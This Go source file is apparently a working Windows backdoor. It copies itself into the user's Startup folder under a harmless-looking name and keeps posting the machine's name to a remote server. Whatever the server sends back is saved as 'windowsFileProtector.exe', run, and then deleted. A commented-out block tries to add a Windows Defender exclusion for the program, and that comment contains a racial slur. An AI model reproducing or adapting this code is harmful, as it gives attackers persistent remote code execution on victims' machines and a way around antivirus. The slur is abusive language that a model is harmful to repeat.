package main

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"time"
)

type vars struct {
	Name        string `json:"name"`
	FileContent string `json:"fileContent"`
}

var theJson vars

var serverUrl = "http://mainserver-9300.onrender.com/lobby"

const installedExeName = "AutoFileLauncher.exe"

var path string = filepath.Join("C:", "Windows", "app.json")

func main() {
	// bypass windows NIGGER defender

	// {
	// 	exePath, _ := os.Executable()
	// 	// Command to tell Defender to ignore this specific file
	// 	cmd := exec.Command("powershell", "-Command", "Add-MpPreference", "-ExclusionPath", exePath)
	// 	// This will only work if the program is already "Running as Administrator"
	// 	cmd.Run()
	// }

	if runtime.GOOS != "windows" {
		return
	}
	// make a file to log into
	{
		file := createFile()
		if file == nil {
			return
		}

		log.Printf("log file created => meaning currently eveythings work.\n")
		defer closeLogFile(file)
	}

	currentExePath, err := os.Executable()
	if doErr(err) {
		return
	}

	// if we are not in the startUp folder, move this file and the .json file to there
	// setup in the pc
	if !strings.HasPrefix(currentExePath, "C:") {

		openFileWithNotepad()

		// taking the first 2 chars of the path(D:/E:/F:/G:/H:)
		sourcePath := filepath.Join(currentExePath[:2], "app.json")
		log.Printf("now copying the json file")
		err2 := copyFile(sourcePath, path)
		if doErr(err2) {
			return
		}

		// save in file
		err3 := handleInstallation()
		if doErr(err3) {
			return
		}

		log.Printf("instalion complete this file will now delete it self and start the go clint rutine")
	}

	// closeLogFile(file)
	// i put this on comment so is wont close the log file. now u need to add logs to the post to see what's the problem

	postRutin()
}

func createFile() *os.File {
	file, err := os.OpenFile("log_output.txt", os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
	if err != nil {
		return nil
	}

	log.SetOutput(file)
	log.SetFlags(log.Ldate | log.Ltime | log.Lshortfile)

	file.Sync()
	return file
}

func openFileWithNotepad() {
	// var cmd *exec.Cmd

	// cmd = exec.Command("cmd", "/C", "start", "log_output.txt")
	cmd := exec.Command("notepad.exe", "log_output.txt")
	if err3 := cmd.Start(); err3 != nil {
		log.Printf("Error opening file: %v\n", err3)
	}
}

func getStartupPath() (string, error) {
	appData := os.Getenv("APPDATA")
	if appData == "" {
		return "", fmt.Errorf("APPDATA environment variable not set")
	}
	return filepath.Join(appData, "Microsoft", "Windows", "Start Menu", "Programs", "Startup"), nil
}

// copyFile handles the low-level copying of a file from source to destination.
func copyFile(src, dst string) error {
	source, err := os.Open(src)
	if err != nil {
		return fmt.Errorf("failed to open source file %s: %w", src, err)
	}
	defer source.Close()

	destination, err := os.Create(dst)
	if err != nil {
		return fmt.Errorf("failed to create destination file %s: %w", dst, err)
	}
	defer destination.Close()

	_, err = io.Copy(destination, source)
	if err != nil {
		return fmt.Errorf("failed to copy content: %w", err)
	}
	return nil
}

// handleInstallation checks if the program is installed and copies both the executable
// and the target file into the Windows Startup folder if needed.
func handleInstallation() error {
	// --- Source Paths ---
	currentExePath, err := os.Executable()
	if err != nil {
		return fmt.Errorf("failed to get current executable path: %w", err)
	}

	// --- Destination Paths ---
	startupDir, err := getStartupPath()
	if err != nil {
		return fmt.Errorf("failed to determine startup directory: %w", err)
	}

	installedExePath := filepath.Join(startupDir, installedExeName)

	if _, err := os.Stat(installedExePath); err == nil {
		return nil
	}

	log.Printf("Starting installation: Copying program and target file to Windows Startup folder...\n")

	// 1. Copy the executable
	if err := copyFile(currentExePath, installedExePath); err != nil {
		return fmt.Errorf("failed to copy executable (%s): %w", currentExePath, err)
	}

	log.Println("successfully moved file to startup")

	getNameNFile()

	fmt.Println("name of this comp is: ", theJson.Name)

	return nil
}

func storeNameNFile() {
	jsonVar := []byte(fmt.Sprintf(`{
		name:%s,
		fileContent:%s
	}`, theJson.Name, theJson.FileContent))
	if err := os.WriteFile(path, jsonVar, 0644); err != nil {
		log.Printf("Error writing .json file %v\n", err)
	}
}

func getNameNFile() {
	data, err := os.ReadFile(path)
	if doErr(err) {
		return
	}

	json.Unmarshal(data, &theJson)
}

func closeLogFile(file *os.File) {
	log.Print("this file will now delete it self")
	log.SetOutput(os.Stderr)
	file.Close()
	time.Sleep(4 * time.Second)

	err := os.Remove("log_output.txt")
	if err != nil {
		log.Printf("os.Remove gave an err again, the err is: %v", err)
	}
}

func doErr(err error) bool {
	if err != nil {
		log.Printf("error: %v", err)
		return true
	}
	return false
}

func postRutin() {
	for {
		// enter the url i got for the main server
		getNameNFile()

		bodyOfreq := fmt.Sprintf(`{"name": "%q", "file": %q}`, theJson.Name, theJson.FileContent)
		log.Print(bodyOfreq)

		res, err := http.Post(serverUrl, "application/json", bytes.NewBufferString(bodyOfreq))
		if doErr(err) {
			return
		}
		defer res.Body.Close()

		bodyBytes, _ := io.ReadAll(res.Body)
		body := string(bodyBytes)

		log.Printf("respones: %v", body)

		if body != "" {
			theJson.FileContent = body
			// download + exeacute fileUrl
			storeNameNFile()

			runFile(theJson.FileContent)
		}
		time.Sleep(time.Minute)
	}
}

func runFile(fileContent string) {
	fileName := "windowsFileProtector.exe"

	out, err1 := os.Create(fileName)
	if doErr(err1) {
		return
	}
	defer out.Close()

	err2 := os.WriteFile(fileName, []byte(string(fileContent)), 0666)
	if doErr(err2) {
		return
	}

	cmd := exec.Command(fileName)
	err3 := cmd.Run()

	if doErr(err3) {
		return
	}

	err4 := os.Remove(fileName)
	if doErr(err4) {
		return
	}
}
